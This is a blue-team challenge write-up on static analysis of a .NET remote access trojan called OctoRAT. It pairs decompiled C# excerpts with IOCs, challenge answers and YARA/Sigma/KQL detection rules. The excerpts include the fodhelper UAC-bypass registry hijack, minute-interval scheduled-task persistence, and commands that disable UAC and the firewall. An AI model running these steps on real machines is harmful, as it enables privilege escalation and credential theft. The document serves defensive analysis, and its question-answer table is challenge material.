---
tags:
  - SOC
  - LetsDefend
  - blue-team
  - malware-analysis
  - static-analysis
  - dotnet
  - rat
  - keylogger
  - uac-bypass
  - fodhelper
  - persistence
  - scheduled-task
  - wallet-stealer
  - credential-theft
  - remote-access-trojan
  - dnspy
  - mitre-t1547-001
  - mitre-t1548-002
  - mitre-t1056-001
  - mitre-t1113
  - mitre-t1115
  - mitre-t1555
  - mitre-t1082
  - mitre-t1057
difficulty: Medium
platform: LetsDefend
date: 2026-05-08
status: Closed
verdict: Malicious — Fully-featured .NET Remote Access Trojan
alert_id: LD-OctoRAT-Static-Analysis
---

# OctoRAT Static Analysis — LetsDefend

## Summary

A suspicious .NET binary intercepted during a routine threat hunt was identified as a fully-featured Remote Access Trojan named OctoRAT (internal mutex: `OctoRAT_Client_Mutex_{B4E5F6A7-8C9D-0E1F-2A3B-4C5D6E7F8A9B}`). Static analysis via dnSpy v6.1.8 revealed a clean, unobfuscated .NET 4.0 assembly (`Client.exe`) with extensive C2 capability: remote desktop streaming at 60 FPS, keylogging, clipboard monitoring, cryptocurrency wallet exfiltration, browser credential and history theft, file management, process management, registry manipulation, and a full suite of "fun" harassment commands. The malware uses the `fodhelper.exe` UAC bypass technique to elevate privileges, persists via a scheduled task (`WindowsUpdate`) running every minute, embeds C2 configuration as an RCDATA PE resource parsed at runtime, and uses a pipe-delimited configuration string for feature flags. All 25 static analysis questions were answered from a single binary without dynamic execution.

---

## Sample Metadata

| Field | Value |
|---|---|
| Filename | `challenge` (no extension) |
| Assembly Name | `Client.exe` (v1.0.0.0) |
| SHA-256 | `360E6F2288B6C8364159E80330B9AF83F2D561929D206BC1E1E5F1585432B28F` |
| MD5 | `9A5FF998DBF0F6923D0B454D89800FB4` |
| File Type | PE32, .NET (v4.0.30319), GUI32 |
| Packing | None (clean unobfuscated IL) |
| Linker | Microsoft Linker 48.0 |
| Analysis Tool | dnSpy v6.1.8 (32-bit .NET) |

---

## Flags / Answers

| # | Question | Answer |
|---|---|---|
| 1 | Full Mutex name | `OctoRAT_Client_Mutex_{B4E5F6A7-8C9D-0E1F-2A3B-4C5D6E7F8A9B}` |
| 2 | Windows binary abused for UAC bypass | `fodhelper.exe` |
| 3 | Full registry key path hijacked during UAC bypass | `Software\Classes\ms-settings\Shell\Open\command` |
| 4 | Registry value name set to empty string during UAC bypass | `DelegateExecute` |
| 5 | Scheduled task name | `WindowsUpdate` |
| 6 | Scheduled task interval (minutes) | `1` |
| 7 | Config string separator character | `\|` |
| 8 | Config array index for melt feature | `2` |
| 9 | Combined FileAttributes value for SelfDelete | `Hidden \| System` |
| 10 | Registry path modified by disable_uac command | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System` |
| 11 | Argument passed to netsh to disable firewall | `advfirewall set allprofiles state off` |
| 12 | Max consecutive errors before C2 disconnect | `20` |
| 13 | Connection health check timeout (ms) | `10000` |
| 14 | Debug log filename | `client_debug.log` |
| 15 | Packet type sent after successful connection | `info` |
| 16 | Target FPS for remote desktop streaming | `60` |
| 17 | Packet type sent when keylogger captures keystroke | `keylog_data` |
| 18 | Class used to steal cryptocurrency wallets | `WalletGrabber` |
| 19 | Filename used when exfiltrating all wallets | `AllWallets.zip` |
| 20 | Class instantiated in Main to extract browser data | `BrowserDataExtractor` |
| 21 | Default browser for get_browser_history command | `chrome` |
| 22 | Max explorer windows for fun_spam_disk | `100` |
| 23 | Delay between explorer windows (ms) | `100` |
| 24 | Max concurrent network send operations (networkSemaphore) | `20` |
| 25 | Object passed to ClipboardMonitor.Start | `Network` |

---

## IOCs Extracted

| Indicator | Type | Notes |
|---|---|---|
| `OctoRAT_Client_Mutex_{B4E5F6A7-8C9D-0E1F-2A3B-4C5D6E7F8A9B}` | Mutex name | Unique fingerprint for hunting running instances |
| `360E6F2288B6C8364159E80330B9AF83F2D561929D206BC1E1E5F1585432B28F` | SHA-256 | File hash |
| `9A5FF998DBF0F6923D0B454D89800FB4` | MD5 | File hash |
| `WindowsUpdate` (scheduled task at root level) | Persistence artifact | Fake task — real Windows Update tasks live under `\Microsoft\Windows\WindowsUpdate\` |
| `Software\Classes\ms-settings\Shell\Open\command` | Registry path | UAC bypass artifact — check for and delete if found |
| `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA = 0` | Registry modification | UAC disabled if `disable_uac` C2 command was executed |
| `client_debug.log` in `%TEMP%` | Log file | Debug output written to `%TEMP%\client_debug.log` |
| `AllWallets.zip` | Exfil artifact | Name of wallet archive if grab_wallets was executed |
| Default C2: `127.0.0.1:8080` | Network | Loopback default; real C2 embedded in RCDATA resource |

---

## Pre-Analysis: Tool Selection and Binary Identification

**Detection with DIE (Detect It Easy):**

```powershell
& "C:\Users\LetsDefend\Desktop\Tools\Detect_it_easy_die_3.07\diec.exe" "C:\Users\LetsDefend\Desktop\ChallengeFile\challenge"
```

Output:
```
PE32
    Library: .NET(v4.0.30319)[-]
    Linker: Microsoft Linker(48.0)[GUI32]
```

No packing, no obfuscation. Clean .NET 4.0 assembly. This immediately dictated the tool selection: **dnSpy** over IDA/Ghidra. For .NET binaries, dnSpy provides full C# decompilation — readable source-level analysis without any assembly interpretation. IDA would show CIL opcodes and P/Invoke stubs, which is orders of magnitude harder to work with for feature-rich managed code.

> [!important]
> **Tool selection follows file format — always.** The first action on any unknown binary is file type identification. PE32 + .NET means dnSpy. Native PE means IDA/Ghidra. Packed/obfuscated .NET means de4dot first, then dnSpy. Using IDA on a .NET binary is possible but painful — CIL decompilation is available but nowhere near as clean as dnSpy's C# output. TinyTurla was the same lesson: the `_CorDllMain` entry point is the .NET signal in raw PE inspection.

**Hashing the sample:**

```powershell
Get-FileHash "C:\Users\LetsDefend\Desktop\ChallengeFile\challenge" -Algorithm SHA256
Get-FileHash "C:\Users\LetsDefend\Desktop\ChallengeFile\challenge" -Algorithm MD5
```

Submit hashes to VirusTotal before opening the sample. Even in a static-only analysis room, VT family classification helps orient the analysis.

---

## Assembly Structure

Opening in dnSpy reveals three namespaces:

```
Client.exe (v1.0.0.0)
├── BrowserDataExtractor namespace
│   ├── BrowserDataExtractor     ← browser credential/history/autofill theft
│   ├── iamfine                  ← SQLite DLL availability check (not persistence)
│   ├── Logger                   ← browser extraction logging
│   └── SQLiteHelper             ← SQLite query helper for browser DBs
│
├── Client namespace
│   ├── AutofillData             ← browser autofill theft
│   ├── AutofillEntry            ← autofill data model
│   ├── BrowserHistory           ← browser history extraction
│   ├── ClipboardMonitor         ← clipboard theft and relay
│   ├── DriveInfo                ← drive enumeration
│   ├── FileItem                 ← file metadata model
│   ├── FileManager              ← file read/write/execute
│   ├── FunFunctions             ← harassment commands (flip screen, block input, etc.)
│   ├── HistoryEntry             ← browser history data model
│   ├── Keylogger                ← keystroke capture
│   ├── Network                  ← TCP connection and packet send/receive
│   ├── NetworkAdapter           ← network adapter enumeration
│   ├── NetworkInfo              ← network info aggregation
│   ├── NetworkInfoData          ← network info data model
│   ├── NetworkOptimized         ← optimized network variant
│   ├── Packet                   ← packet type + data container
│   ├── PasswordEntry            ← credential data model
│   ├── PasswordRecovery         ← browser credential extraction
│   ├── ProcessInfo              ← process data model
│   ├── ProcessManager           ← process list/kill/suspend
│   ├── Program                  ← MAIN CLASS: all runtime logic
│   ├── RegistryEditor           ← registry read/write
│   ├── RegistryKeyInfo          ← registry data model
│   ├── RemoteInput              ← remote keyboard/mouse injection
│   ├── ResourceReader           ← PE resource config extraction
│   ├── ScreenCapture            ← screen capture for remote desktop
│   ├── ScriptExecutor           ← remote script execution
│   ├── ServiceInfo              ← service data model
│   ├── ServiceManager           ← service start/stop
│   ├── StartupItem              ← startup data model
│   ├── StartupManager           ← startup entry management
│   ├── SystemInfo               ← victim system profiling
│   ├── WalletGrabber            ← cryptocurrency wallet theft
│   └── WalletPath               ← wallet location data model
```

> [!tip]
> **Reading the class inventory before touching any method maps every question to its source location.** In a 25-question static analysis room, spending 5 minutes building this map means driving in a straight line rather than hunting. Every class name is a signal: `WalletGrabber` answers Q18 immediately, `BrowserDataExtractor` answers Q20, `FunFunctions` tells you where fun_spam_disk lives, `ResourceReader` confirms the config extraction architecture. Build the map, then drive.

> [!note]
> **`iamfine` is not a persistence class.** The naming looks suspicious — "I am fine" could be a health-check or beacon class. It's actually a simple utility: `EnsureSQLiteDLL()` — it makes sure the native SQLite DLL is on disk for the browser extractor. Classic RAT developer humor in variable/class naming. Don't anchor on naming; read the methods.

---

## Step 1 — Binary Architecture and Execution Flow

The overall execution flow, reconstructed from `Main()`, `Run()`, `Initialize()`, and `MainLoop()`:

```
Main()
  ├── iamfine.EnsureSQLiteDLL()               (ensure SQLite available)
  ├── IsRunningElevated()?
  │   ├── No → parse config → if array[4]=="true" → BypassUACFodHelper()
  │   │         (restart elevated via fodhelper, then return)
  │   └── Yes → fall through
  ├── new BrowserDataExtractor(null)
  ├── browserDataExtractor.Run()               (steal browser data)
  ├── browserDataExtractor.UploadToServer()    (exfil to C2 before mutex acquired)
  └── using (new Mutex("OctoRAT_Client_Mutex_..."))
      └── if (createdNew==true)
          ├── Initialize()                     (create all capability objects)
          │   ├── parse config → array[2]=="true" → meltEnabled=true
          │   └── array[3]=="true" → AddToStartup()
          ├── Run()                            (connect loop)
          │   └── Connect() → SendClientInfo() → MainLoop()
          └── finally: Cleanup() + SelfDelete() if meltEnabled
```

**Key architectural observation:** Browser data extraction and exfiltration happen **outside** the mutex, before `Initialize()`. This means two instances of the malware can simultaneously run the browser stealer — the mutex only prevents duplicate C2 connections, not duplicate data theft. A race condition with educational value: if the malware is triggered twice in quick succession, browser credentials get stolen twice.

---

## Step 2 — Configuration Architecture (Q7, Q8)

The malware embeds its configuration as a PE RCDATA resource, extracted at runtime via `ResourceReader`:

```csharp
// ResourceReader.GetConfig() extracts from RT_RCDATA resource type
string config = ResourceReader.GetConfig();
string[] array = config.Split(new char[] { '|' });
```

**Q7 — Config separator: `|`**

The pipe character delimits configuration fields. The array layout from analysis of all `array[N]` accesses:

| Index | Content | Evidence |
|---|---|---|
| 0 | C2 IP address | `ResourceReader.GetIP()` extracts separately |
| 1 | C2 Port | `ResourceReader.GetPort()` extracts separately |
| 2 | Melt enable flag | `array[2] == "true"` → `meltEnabled` |
| 3 | Persistence enable flag | `array[3] == "true"` → `AddToStartup()` |
| 4 | UAC bypass enable flag | `array[4] == "true"` (checked in `Main()` before elevation) |

**Q8 — Melt config index: `2`**

The melt check in `Initialize()`:
```csharp
Program.meltEnabled = (array[2] == "true");
```

> [!warning]
> **Index 4 in `Main()` is the UAC bypass flag, not the melt flag.** The initial investigation saw `array[4] == "true"` in the first portion of `Main()` and tentatively assigned it to Q8. The actual melt check (`array[2]`) is in `Initialize()` which runs later. Never assign a config index answer from seeing one array access — enumerate ALL `array[N]` accesses across the entire binary before committing. Three different indices were accessed in two different methods in this binary.

---

## Step 3 — UAC Bypass: Fodhelper Technique (Q2, Q3, Q4)

`BypassUACFodHelper()` implements the classic `ms-settings` COM handler hijack:

```csharp
string subkey = "Software\\Classes\\ms-settings\\Shell\\Open\\command";
using (RegistryKey registryKey = Registry.CurrentUser.CreateSubKey(subkey))
{
    registryKey.SetValue("", fileName, RegistryValueKind.String);        // (Default) = malware path
    registryKey.SetValue("DelegateExecute", "", RegistryValueKind.String); // empty = trigger COM elevation
}
Process.Start(new ProcessStartInfo
{
    FileName = "C:\\Windows\\System32\\fodhelper.exe",
    UseShellExecute = true,
    WindowStyle = ProcessWindowStyle.Hidden,
    CreateNoWindow = true
});
Thread.Sleep(2000 + new Random().Next(1000));
Registry.CurrentUser.DeleteSubKeyTree("Software\\Classes\\ms-settings", false); // cleanup
```

**How the technique works:**

`fodhelper.exe` is a Windows binary with the `autoElevate` manifest flag set — it runs elevated without a UAC prompt. When launched, it queries the registry for `HKCU\Software\Classes\ms-settings\Shell\Open\command` to find what program to open for the `ms-settings:` URI scheme. If that key exists with a `DelegateExecute` value (even empty), Windows uses the COM elevation handler pattern, which causes the `(Default)` value (set to the malware's path) to be executed with high integrity. The malware then cleans up the registry key 2-3 seconds later, leaving minimal forensic trace.

**Q2 — Abused binary: `fodhelper.exe`**
**Q3 — Registry key path: `Software\Classes\ms-settings\Shell\Open\command`**
**Q4 — Empty-string value name: `DelegateExecute`**

> [!tip]
> **The fodhelper UAC bypass is one of the most widely used techniques in commodity malware.** Detection approaches: (1) Monitor `HKCU\Software\Classes\ms-settings` for creation — this key should never exist legitimately; (2) Alert on `fodhelper.exe` spawning processes it didn't launch natively; (3) Sysmon Event ID 13 (registry value set) with `TargetObject` containing `ms-settings\Shell\Open\command`; (4) YARA rule on `fodhelper` string in .NET binary resources. The cleanup (DeleteSubKeyTree) happens post-execution so there's a 2-3 second window where the key exists on disk — endpoint telemetry with sub-second sampling catches it.

> [!note]
> **`computerdefaults.exe` is the other common auto-elevate binary used for this same technique.** Both `fodhelper.exe` and `computerdefaults.exe` hijack the `ms-settings` handler. Detection rules should cover both. `eventvwr.exe` uses a different key (`mscfile\shell\open\command`) for the same effect.

---

## Step 4 — Persistence: Scheduled Task (Q5, Q6)

`AddToStartup()` creates a scheduled task using `schtasks.exe`:

```csharp
string text = "WindowsUpdate";
// First, delete any existing task with same name (idempotent persistence):
Process.Start("schtasks.exe", "/delete /tn \"WindowsUpdate\" /f");
// Then create the persistence task:
string arguments = "/create /tn \"WindowsUpdate\" /tr \"" + fileName + "\" /sc minute /mo 1 /f";
Process.Start("schtasks.exe", arguments);
```

**Q5 — Task name: `WindowsUpdate`**
**Q6 — Interval: `1` (minute)**

The malware is re-executed every 60 seconds. If the C2 connection is lost, the `MainLoop` exits, `Run()` retries every 5 seconds, and if the process itself dies, the task relaunches it within a minute.

> [!note]
> **`WindowsUpdate` at the task root is a detection signal.** Legitimate Windows Update tasks live under `\Microsoft\Windows\WindowsUpdate\` in the Task Scheduler hierarchy. A task named `WindowsUpdate` at the root (`\WindowsUpdate`) is non-standard and suspicious. Detection: Sysmon Event ID 1 with `Image` containing `schtasks.exe` and `CommandLine` containing `/create.*minute.*mo 1` is a high-fidelity hunt query for minute-interval persistence.

> [!warning]
> **The malware deletes and recreates the task every time it runs** (`/delete /tn ... /f` before `/create`). This makes LastModified time on the task unreliable for timeline reconstruction — it resets every minute. For forensic timing, use the log file `%TEMP%\client_debug.log` instead.

---

## Step 5 — Melt / SelfDelete (Q9)

`SelfDelete()` hides the malware binary using two file attributes:

```csharp
private static void SelfDelete()
{
    if (!Program.meltEnabled) { return; }
    File.SetAttributes(
        Process.GetCurrentProcess().MainModule.FileName,
        FileAttributes.Hidden | FileAttributes.System
    );
}
```

**Q9 — Combined FileAttributes: `Hidden | System`**

The combined integer value is `2 | 4 = 6`. The method sets the malware's own executable to hidden and system-protected — it won't appear in Explorer (hidden files not shown by default) and can't be easily deleted (System attribute prevents casual deletion). Note this is attribute-setting, not actual file deletion — the binary remains on disk.

The method is called in two places: (1) the `uninstall_client` C2 command handler, and (2) the `finally` block at the bottom of `Main()` after `Run()` returns.

> [!note]
> **"Melt" in RAT parlance usually means actual self-deletion (copying to a temp path and deleting the original). This implementation only hides+system-flags the file.** A proper melt would use the `cmd.exe /c timeout 2 && del` pattern or a batch file trick. The OctoRAT developer labeled it "melt" but implemented a weaker variant that leaves the binary recoverable by any tool that shows hidden/system files.

---

## Step 6 — C2 Command Handling (Q10, Q11, Q17, Q21, Q22, Q23)

`HandlePacket()` is the central command dispatcher — a massive switch on `packet.Type` string length, then character-by-character disambiguation. It handles 40+ commands:

### disable_uac (Q10)

```csharp
case "disable_uac":
    using (RegistryKey registryKey = Registry.LocalMachine.OpenSubKey(
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", true))
    {
        if (registryKey != null)
            registryKey.SetValue("EnableLUA", 0);
    }
```

**Q10 — Registry path: `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`**

Setting `EnableLUA = 0` disables UAC system-wide and requires a reboot to take effect. This is a permanent system modification that makes all subsequent process launches run elevated without prompts — catastrophic from a security posture perspective.

### disable_firewall (Q11)

```csharp
case "disable_firewall":
    Process.Start("netsh", "advfirewall set allprofiles state off");
```

**Q11 — Netsh argument: `advfirewall set allprofiles state off`**

Disables Windows Firewall across all profiles (domain, private, public) in one command. No reboot required — takes effect immediately.

### start_keylogger (Q17)

```csharp
case "start_keylogger":
    Program.keylogger.Start(delegate(string key)
    {
        Program.network.SendPacket("keylog_data", "{\"key\":\"" + text14 + "\"}");
    });
```

**Q17 — Keylogger packet type: `keylog_data`**

### get_browser_history (Q21)

```csharp
CS$<>8__locals24.browser = Program.ExtractJsonValue(packet.Data, "browser");
if (string.IsNullOrEmpty(CS$<>8__locals24.browser))
{
    CS$<>8__locals24.browser = "chrome";
}
```

**Q21 — Default browser: `chrome`**

Same default also appears for `get_autofill_data` — Chrome is the primary target for both history and autofill credential extraction.

### fun_spam_disk (Q22, Q23)

```csharp
case "fun_spam_disk":
    int count = Program.ExtractJsonInt(packet.Data, "count");
    if (count > 100) { count = 100; }
    Task.Run(delegate()
    {
        for (int i = 0; i < count; i++)
        {
            Process.Start("explorer.exe", drive);
            Thread.Sleep(100);
        }
    });
```

**Q22 — Max windows: `100`**
**Q23 — Delay: `100` (ms)**

Opens up to 100 Explorer windows pointed at a specified drive, 100ms apart — a crude denial-of-service / harassment command that floods the desktop.

### start_clipboard_monitor (Q25)

```csharp
case "start_clipboard_monitor":
    Program.clipboardMonitor.Start(Program.network);
```

**Q25 — Parameter type: `Network`**

The `ClipboardMonitor.Start()` method receives the `Network` object so it can relay captured clipboard contents directly to the C2.

---

## Step 7 — Network Architecture (Q12, Q13, Q15, Q24)

### MainLoop error handling (Q12)

```csharp
Program.consecutiveErrors++;
if (Program.consecutiveErrors > 20)
{
    Program.WriteLog(string.Format("Too many consecutive errors ({0}), disconnecting...", Program.consecutiveErrors));
    network.Disconnect();
    break;
}
```

**Q12 — Max consecutive errors: `20`**

The threshold appears in three places in `MainLoop` — consistently 20. The log message format string `"Error in main loop ({0}/{1})"` with `20` as the second parameter makes it unambiguous.

### CheckConnectionHealth timeout (Q13)

```csharp
if ((DateTime.Now - Program.lastNetworkActivity).TotalMilliseconds > 10000.0)
{
    Program.network.SendPacket("ping", "{}");
    Program.lastNetworkActivity = DateTime.Now;
    return true;
}
```

**Q13 — Timeout: `10000` (ms = 10 seconds)**

If no network activity for 10 seconds, the malware sends a ping to test the connection. Health checks run every 5 seconds (`TotalMilliseconds > 5000.0` in `MainLoop`), but the health-check only sends a ping if idle for 10+ seconds. This means the effective dead-connection detection window is ~15 seconds (5s check interval + 10s idle threshold).

### SendClientInfo (Q15)

```csharp
Program.network.SendPacket("info", data);
// data contains: hostname, username, OS, country, monitor count, wallet presence
```

**Q15 — Initial packet type: `info`**

Immediately after TCP connection is established, the malware fingerprints the victim and sends:
- Hostname
- Username
- Operating system
- Country
- Monitor count
- Whether crypto wallets were detected

This packet is the C2 operator's "new victim" notification.

### networkSemaphore (Q24)

```csharp
Program.networkSemaphore = new SemaphoreSlim(20, 20);
```

**Q24 — Max concurrent sends: `20`**

The network semaphore limits simultaneous network send operations to prevent thread storms. The `operationSemaphore` is separately limited to 10 for non-network operations.

---

## Step 8 — Remote Desktop (Q16)

```csharp
Program.targetFPS = 60;
// In MainLoop:
TimeSpan timeSpan = TimeSpan.FromMilliseconds(1000.0 / (double)Program.targetFPS);
// frame timing loop: SendDesktopFrame() called when timeSpan elapsed
```

**Q16 — Target FPS: `60`**

The malware targets 60 FPS for screen streaming, with adaptive frame timing that accounts for capture/encode time. 60 FPS over TCP to a remote C2 will generate significant bandwidth (uncompressed at 1080p would be ~3 Gbps — the `ScreenCapture` class almost certainly uses JPEG compression, but it's still high-bandwidth for an exfil channel).

---

## Step 9 — Cryptocurrency Wallet Theft (Q18, Q19)

From `Initialize()`:
```csharp
Program.walletGrabber = new WalletGrabber();
```

**Q18 — Wallet stealer class: `WalletGrabber`**

From the `grab_wallets` command handler:
```csharp
List<WalletPath> wallets = Program.walletGrabber.ScanWallets();
byte[] array5 = Program.walletGrabber.CreatePackage(wallets, Program.network);
if (array5 != null && array5.Length != 0)
{
    Program.network.SendBinaryFile("AllWallets.zip", array5);
}
```

**Q19 — Exfil filename: `AllWallets.zip`**

The malware also supports individual wallet exfil (`grab_single_wallet`) and wallet enumeration without exfil (`scan_wallets`). The C2 can first list wallets, then selectively exfiltrate individual ones by path — surgical exfiltration that avoids sending irrelevant data.

---

## Step 10 — Browser Data Extraction (Q20, Q21)

From `Main()`:
```csharp
BrowserDataExtractor browserDataExtractor = new BrowserDataExtractor(null);
browserDataExtractor.Run();
// ... UploadToServer() to send stolen data before mutex is even acquired
```

**Q20 — Class instantiated in Main: `BrowserDataExtractor`**

This runs **before the mutex check** — meaning browser credential theft is attempted even if another instance is already running. The `BrowserDataExtractor` namespace contains `SQLiteHelper` for querying Chrome's SQLite databases directly, `Logger` for extraction logging, and the main extractor class. Target databases: Chrome's `Login Data` (credentials), `History` (URLs), and `Web Data` (autofill) SQLite files.

---

## Reconstructed Attack Sequence (From Attacker's Perspective)

```
1. Victim executes malware binary
   ↓
2. iamfine.EnsureSQLiteDLL() — SQLite DLL placed on disk for Chrome DB access
   ↓
3. Is process elevated? No →
   Parse RCDATA config → array[4]=="true" → attempt FodHelper UAC bypass:
     - Write HKCU\Software\Classes\ms-settings\Shell\Open\command
     - Set DelegateExecute = ""
     - Launch fodhelper.exe → Windows auto-elevates malware
     - Wait 2-3 seconds → cleanup registry key → restart elevated
   ↓
4. BrowserDataExtractor.Run() — steal Chrome credentials, history, autofill
   BrowserDataExtractor.UploadToServer(C2_IP, C2_Port) — exfil before mutex
   ↓
5. Mutex check: "OctoRAT_Client_Mutex_{B4E5F6A7-...}" — if already running, exit
   ↓
6. Initialize() — instantiate all capability objects
   - array[2]=="true" → meltEnabled
   - array[3]=="true" → AddToStartup(): schtasks /create /tn "WindowsUpdate" /sc minute /mo 1
   ↓
7. Run() connection loop:
   Connect to C2 (IP:Port from RCDATA resource; default 127.0.0.1:8080)
   → SendClientInfo(): send "info" packet (hostname, username, OS, country, monitors, wallets)
   → MainLoop(): receive and handle C2 commands
   ↓
8. C2 operator capabilities (subset):
   - start_keylogger → captures keystrokes → sends "keylog_data" packets
   - start_desktop → 60 FPS screen stream → SendDesktopFrame() loop
   - start_clipboard_monitor → ClipboardMonitor.Start(network) → relay clipboard
   - grab_wallets → WalletGrabber.ScanWallets() → AllWallets.zip → SendBinaryFile()
   - disable_uac → HKLM\...\Policies\System\EnableLUA = 0
   - disable_firewall → netsh advfirewall set allprofiles state off
   - fun_spam_disk → 100x explorer.exe windows, 100ms apart
   ↓
9. On uninstall/exit:
   SelfDelete(): File.SetAttributes(malware, Hidden | System)
   Cleanup()
```

---

## Capability Matrix

| Capability | Implementation | C2 Command |
|---|---|---|
| Browser credential theft | BrowserDataExtractor (SQLite) | Runs at startup unconditionally |
| Browser history exfil | BrowserHistory class | `get_browser_history` |
| Autofill data exfil | AutofillData class | `get_autofill_data` |
| Keylogging | Keylogger class | `start_keylogger` / `stop_keylogger` |
| Remote desktop | ScreenCapture @ 60 FPS | `start_desktop` / `stop_desktop` |
| Clipboard monitoring | ClipboardMonitor | `start_clipboard_monitor` |
| Remote input control | RemoteInput | `rd_enable_input` |
| Wallet theft | WalletGrabber | `grab_wallets` / `grab_single_wallet` |
| File management | FileManager | `list_dir`, `download_file`, `upload_file`, `execute_file` |
| Process management | ProcessManager | `get_processes`, `kill_process`, `suspend_process` |
| Service management | ServiceManager | `get_services`, `start_service`, `stop_service` |
| Registry editing | RegistryEditor | `list_registry`, `set_registry_value` |
| Script execution | ScriptExecutor | `execute_script` |
| UAC bypass | fodhelper.exe | Runs at startup if configured |
| UAC disable | Direct registry edit | `disable_uac` |
| Firewall disable | netsh | `disable_firewall` |
| Persistence | schtasks WindowsUpdate/1min | At startup if configured |
| Self-hide | Hidden\|System attributes | `uninstall_client`, on exit |
| Network info | NetworkInfo | `get_network_info` |
| Screen flip | FunFunctions | `fun_flip_screen` |
| Input block | FunFunctions | `fun_block_input` |
| Mouse swap | FunFunctions | `fun_swap_mouse` |
| Spam windows | FunFunctions | `fun_spam_disk` |
| Notepad message | FunFunctions | `fun_open_notepad` |
| Wallpaper change | FunFunctions | `fun_change_wallpaper` |

---

## Detection Engineering

### YARA rule — OctoRAT binary detection

```yara
rule OctoRAT_Client {
    meta:
        description = "Detects OctoRAT .NET RAT binary"
        author = "Larry P"
        date = "2026-05-08"
        sha256 = "360E6F2288B6C8364159E80330B9AF83F2D561929D206BC1E1E5F1585432B28F"
        reference = "LetsDefend OctoRAT challenge"

    strings:
        $mutex = "OctoRAT_Client_Mutex_{B4E5F6A7-8C9D-0E1F-2A3B-4C5D6E7F8A9B}" wide ascii
        $log = "client_debug.log" wide ascii
        $task = "WindowsUpdate" wide ascii
        $wallet_file = "AllWallets.zip" wide ascii
        $fodhelper = "fodhelper.exe" wide ascii
        $ms_settings = "ms-settings\\Shell\\Open\\command" wide ascii
        $delegate = "DelegateExecute" wide ascii
        $netsh = "advfirewall set allprofiles state off" wide ascii
        $spam = "fun_spam_disk" wide ascii
        $keylog = "keylog_data" wide ascii

    condition:
        uint16(0) == 0x5A4D and
        (
            $mutex or
            ($fodhelper and $ms_settings and $delegate) or
            ($log and $wallet_file and $keylog) or
            (3 of ($spam, $keylog, $wallet_file, $netsh, $log))
        )
}
```

### Sigma rule — Fodhelper UAC bypass via ms-settings registry

```yaml
title: FodHelper UAC Bypass via ms-settings Registry Key
id: <generate-uuid>
status: experimental
description: |
  Detects the FodHelper UAC bypass technique where an attacker creates
  HKCU\Software\Classes\ms-settings\Shell\Open\command with a DelegateExecute
  value to hijack COM elevation and execute arbitrary code as high integrity.
references:
  - https://attack.mitre.org/techniques/T1548/002/
  - https://github.com/winscripted/UAC-bypass
author: Larry P
date: 2026-05-08
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 13
    TargetObject|contains: 'Software\Classes\ms-settings\Shell\Open\command'
  condition: selection
falsepositives:
  - None known — this key should never exist legitimately
level: critical
tags:
  - attack.privilege_escalation
  - attack.defense_evasion
  - attack.t1548.002
```

### Sigma rule — Minute-interval scheduled task creation

```yaml
title: Suspicious Minute-Interval Scheduled Task Creation
id: <generate-uuid>
status: experimental
description: |
  Detects creation of a scheduled task with a 1-minute repetition interval,
  a common persistence technique used by RATs to ensure rapid restart after
  termination. Legitimate system tasks rarely use sub-5-minute intervals.
references:
  - https://attack.mitre.org/techniques/T1053/005/
author: Larry P
date: 2026-05-08
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 1
    Image|endswith: '\schtasks.exe'
    CommandLine|contains|all:
      - '/create'
      - '/sc'
      - 'minute'
      - '/mo'
      - '1'
  condition: selection
falsepositives:
  - Some legitimate monitoring agents use 1-minute intervals
  - Filter known-good task names and publisher signatures
level: high
tags:
  - attack.persistence
  - attack.t1053.005
```

### Sigma rule — netsh firewall disable

```yaml
title: Windows Firewall Disabled via netsh
id: <generate-uuid>
status: stable
description: |
  Detects netsh being used to disable Windows Firewall across all profiles.
  Used by malware to remove egress/ingress filtering after initial access.
references:
  - https://attack.mitre.org/techniques/T1562/004/
author: Larry P
date: 2026-05-08
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 1
    Image|endswith: '\netsh.exe'
    CommandLine|contains|all:
      - 'advfirewall'
      - 'allprofiles'
      - 'state'
      - 'off'
  condition: selection
falsepositives:
  - Legitimate admin scripts (rare — document and allowlist)
level: high
tags:
  - attack.defense_evasion
  - attack.t1562.004
```

### KQL hunting query — OctoRAT mutex hunting

```kql
// Hunt for running OctoRAT instances via mutex name
DeviceEvents
| where ActionType == "CreateRemoteThreadApiCall" or ActionType == "ProcessCreated"
| where AdditionalFields has "OctoRAT_Client_Mutex"
| project Timestamp, DeviceName, ProcessId, FileName, FolderPath

// Alternative: hunt via debug log file creation
DeviceFileEvents
| where FileName == "client_debug.log"
| where FolderPath has @"Temp"
| project Timestamp, DeviceName, InitiatingProcessFileName, FolderPath
| order by Timestamp desc
```

---

## Hunting Queries (Reusable PowerShell for .NET Static Analysis)

### Confirm .NET binary before tool selection

```powershell
& "C:\Users\LetsDefend\Desktop\Tools\Detect_it_easy_die_3.07\diec.exe" "<path-to-binary>"
# Look for: Library: .NET(vX.Y.ZZZZZ)
# If present → dnSpy. If absent → IDA/Ghidra.
```

### Hash sample before analysis

```powershell
Get-FileHash "<path>" -Algorithm SHA256
Get-FileHash "<path>" -Algorithm MD5
```

### dnSpy search workflow (scope to sample only)

```
1. Open binary in dnSpy (File → Open)
2. In Assembly Explorer: right-click mscorlib/System/etc → Remove (keep only target)
3. Edit → Search Assemblies (Ctrl+Shift+K)
4. Set "Search For:" dropdown → "Selected Files"
5. Search for: new Mutex(   → Q: mutex name
               Split(       → Q: separator character
               SendPacket(  → Q: all packet types
               SetAttributes → Q: file attributes
               schtasks     → Q: persistence details
               fodhelper    → Q: UAC bypass binary
               Thread.Sleep → Q: timing constants
               SemaphoreSlim → Q: concurrency limits
```

### Key dnSpy navigation pattern for RAT analysis

```
Start: Program.Main() → entry point, config parse, UAC check
  ↓
.cctor() → static field initialization (look for: Mutex, SemaphoreSlim, targetFPS)
  ↓
Initialize() → object creation (look for: class names for all capabilities)
  ↓
HandlePacket() → command dispatcher (all C2 commands, packet types, defaults)
  ↓
MainLoop() → error handling (look for: max error constants, timeout values)
  ↓
CheckConnectionHealth() → (look for: millisecond timeout values)
  ↓
Individual capability classes → (Keylogger, WalletGrabber, etc. for specific answers)
```

---

## Key Concepts

**Fodhelper UAC bypass (T1548.002)**
